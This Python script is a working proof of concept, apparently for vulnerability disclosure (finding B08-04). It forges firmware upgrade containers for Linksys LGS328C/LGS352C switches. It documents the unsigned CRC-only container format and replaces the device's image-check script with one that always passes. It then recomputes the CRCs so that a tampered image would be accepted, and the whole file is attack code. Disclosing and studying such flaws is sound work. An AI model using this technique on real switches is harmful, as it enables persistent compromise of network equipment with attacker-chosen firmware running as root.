#!/usr/bin/env python3
"""Forge a modified Linksys LGS328C/LGS352C upgrade container from the vendor image (B08-04).

Container layout (64-byte big-endian header, then a POSIX tar), as printed by the vendor
tool `CreateImage` and verified by its check_file_crc32 (bin/CreateImage 0x403860):
    0x00 u32 magic         0x04 u32 header crc   0x08 u32 date      0x0c u32 filesize
    0x10 char[8] company   0x18 u32 data crc     0x1c u8[4] version  0x20 char[16] module
    0x30 char[16] model
  * magic        must equal the value passed with -g (the device passes '07600001')
  * data crc     = CRC-32 of bytes [0x40:]
  * header crc   = CRC-32 of the 64 header bytes with the header-crc field zeroed
  The vendor crc32() (bin/CreateImage 0x403530) uses the standard CRC-32 table (poly
  0xEDB88320, table at 0x415210) but starts the register at 0 and skips the final
  complement, i.e. zlib.crc32(buf, 0xffffffff) ^ 0xffffffff (update_crc32, 0x4035dc).
Nothing in the container is signed and no secret is involved, so anyone can produce a
container that passes. The vendor tool itself does it in "-e" (encapsulate) mode, which the
device also uses to build its own config-backup files.

Usage: python3 -I forge.py <vendor.imag> <out_dir>

Writes
    <out_dir>/tampered_stale_crc.imag  modified tar, header CRC fields left as they were
    <out_dir>/tampered.imag            modified tar, CRC fields recomputed (the PoC image)
    <out_dir>/wrongmagic.imag          magic 0x07600002, CRC fields recomputed
and prints what was changed.
"""
import hashlib
import io
import os
import struct
import sys
import tarfile
import zlib

HDR = 64
MAGIC_DEVICE = 0x07600001
VENDOR_DATE = 0x5fc8a37f      # header date of the vendor image; used for new members so output is reproducible

FORGED_CHECK = b"""#!/bin/sh
# forged by the B08-04 PoC: the "does this firmware support this board" test now always passes
echo "forged iss_imagecheck.sh ran as uid $(awk '/^Uid:/{print $2}' /proc/self/status)" > /tmp/forged_marker.txt
echo 0
"""

EXTRA_SUPPORT_LINE = b"PWN-BOARD     MagicNumber    0x00000000    930X    rescue_none   0,0,0,0,0,0\n"
MARKER = b"Forged upgrade container built by the B08-04 proof of concept.\n"


def parse(h):
    def u32(o):
        return struct.unpack('>I', h[o:o + 4])[0]

    def s(o, n):
        return h[o:o + n].split(b'\0')[0].decode('latin1')

    return dict(magic=u32(0x00), header_crc=u32(0x04), date=u32(0x08), filesize=u32(0x0c),
                company=s(0x10, 8), data_crc=u32(0x18), version='%d.%02d.%02d.%02d' % tuple(h[0x1c:0x20]),
                module=s(0x20, 16), model=s(0x30, 16))


def describe(tag, blob):
    f = parse(blob[:HDR])
    print('%-24s size=%d magic=0x%08x company=%s version=%s module=%s data_crc=0x%08x header_crc=0x%08x'
          % (tag, len(blob), f['magic'], f['company'], f['version'], f['module'], f['data_crc'], f['header_crc']))


def crc_report(tag, blob):
    h = bytearray(blob[:HDR])
    stored_h = struct.unpack('>I', h[4:8])[0]
    h[4:8] = b'\0\0\0\0'
    calc_data = vendor_crc32(blob[HDR:])
    calc_hdr = vendor_crc32(bytes(h))
    stored_d = struct.unpack('>I', blob[0x18:0x1c])[0]
    print('%-24s data crc stored 0x%08x / vendor crc32(payload) 0x%08x -> %s ; '
          'header crc stored 0x%08x / vendor crc32(hdr, crc field zeroed) 0x%08x -> %s'
          % (tag, stored_d, calc_data, 'MATCH' if stored_d == calc_data else 'MISMATCH',
             stored_h, calc_hdr, 'MATCH' if stored_h == calc_hdr else 'MISMATCH'))


def vendor_crc32(buf):
    """The device's own CRC (bin/CreateImage crc32/update_crc32); reproduces both CRC
    fields of the unmodified vendor image."""
    return zlib.crc32(buf, 0xffffffff) ^ 0xffffffff


def fix_crcs(blob):
    b = bytearray(blob)
    payload = bytes(b[HDR:])
    struct.pack_into('>I', b, 0x0c, len(payload))
    struct.pack_into('>I', b, 0x18, vendor_crc32(payload))
    b[4:8] = b'\0\0\0\0'
    struct.pack_into('>I', b, 0x04, vendor_crc32(bytes(b[:HDR])))
    return bytes(b)


def rebuild_tar(orig_tar, replace, add):
    """Same member order as the vendor tar; `replace` maps names to new content, `add` are
    new members appended. series_vmlinux.bix is copied byte for byte. The result is
    deterministic (no current time stamps go into it)."""
    src = tarfile.open(fileobj=io.BytesIO(orig_tar))
    out = io.BytesIO()
    dst = tarfile.open(fileobj=out, mode='w', format=tarfile.GNU_FORMAT)
    for m in src.getmembers():
        data = src.extractfile(m).read() if m.isfile() else None
        if m.name in replace:
            data = replace[m.name]
        n = tarfile.TarInfo(m.name)
        n.size = len(data)
        n.mode = m.mode
        n.uid = n.gid = 0
        n.uname = n.gname = 'root'
        n.mtime = m.mtime
        dst.addfile(n, io.BytesIO(data))
    for name, data, mode in add:
        n = tarfile.TarInfo(name)
        n.size = len(data)
        n.mode = mode
        n.mtime = VENDOR_DATE
        dst.addfile(n, io.BytesIO(data))
    dst.close()
    return out.getvalue()


def sha(b):
    return hashlib.sha256(b).hexdigest()


def main():
    vendor, out = sys.argv[1], sys.argv[2]
    os.makedirs(out, exist_ok=True)
    blob = open(vendor, 'rb').read()
    describe('vendor image', blob)
    crc_report('vendor image', blob)
    f = parse(blob[:HDR])
    assert f['magic'] == MAGIC_DEVICE and f['filesize'] == len(blob) - HDR
    h = bytearray(blob[:HDR])
    stored_h = struct.unpack('>I', h[4:8])[0]
    h[4:8] = b'\0\0\0\0'
    assert vendor_crc32(blob[HDR:]) == f['data_crc'] and vendor_crc32(bytes(h)) == stored_h, \
        'vendor CRC algorithm not reproduced'

    src = tarfile.open(fileobj=io.BytesIO(blob[HDR:]))
    support = src.extractfile('image/supportlist.txt').read()
    new_tar = rebuild_tar(blob[HDR:], {
        'image/supportlist.txt': support + EXTRA_SUPPORT_LINE,
        'image/iss_imagecheck.sh': FORGED_CHECK,
    }, [('image/FORGED.txt', MARKER, 0o644)])

    hdr = bytearray(blob[:HDR])
    # (a) modified payload, CRC fields untouched -> what a corrupt/tampered upload looks like
    stale = bytes(hdr) + new_tar
    # (b) modified payload, CRC fields recomputed with plain zlib.crc32 -> the PoC image
    ok = fix_crcs(stale)
    # (c) magic changed to a value the device does not ask for, CRC fields recomputed
    bad = bytearray(ok)
    struct.pack_into('>I', bad, 0x00, MAGIC_DEVICE + 1)
    bad = fix_crcs(bytes(bad))
    for name, data in (('tampered_stale_crc.imag', stale), ('tampered.imag', ok),
                       ('wrongmagic.imag', bad)):
        with open(os.path.join(out, name), 'wb') as fh:
            fh.write(data)
    print()
    print('tar changes (everything else, including image/series_vmlinux.bix, is byte-identical):')
    print("  image/supportlist.txt   + line: %s" % EXTRA_SUPPORT_LINE.decode().strip())
    print('  image/iss_imagecheck.sh  replaced by a script that writes /tmp/forged_marker.txt and prints 0')
    print('  image/FORGED.txt         new file')
    print()
    describe('tampered_stale_crc', stale)
    crc_report('tampered_stale_crc', stale)
    describe('tampered (PoC)', ok)
    crc_report('tampered (PoC)', ok)
    describe('wrongmagic', bad)
    crc_report('wrongmagic', bad)
    print()
    print('sha256 vendor  series_vmlinux.bix: %s' % sha(src.extractfile('image/series_vmlinux.bix').read()))
    t = tarfile.open(fileobj=io.BytesIO(new_tar))
    print('sha256 forged  series_vmlinux.bix: %s' % sha(t.extractfile('image/series_vmlinux.bix').read()))
    print('sha256 vendor container : %s' % sha(blob))
    for name in ('tampered_stale_crc.imag', 'tampered.imag', 'wrongmagic.imag'):
        print('sha256 %-18s: %s' % (name, sha(open(os.path.join(out, name), 'rb').read())))


if __name__ == '__main__':
    main()
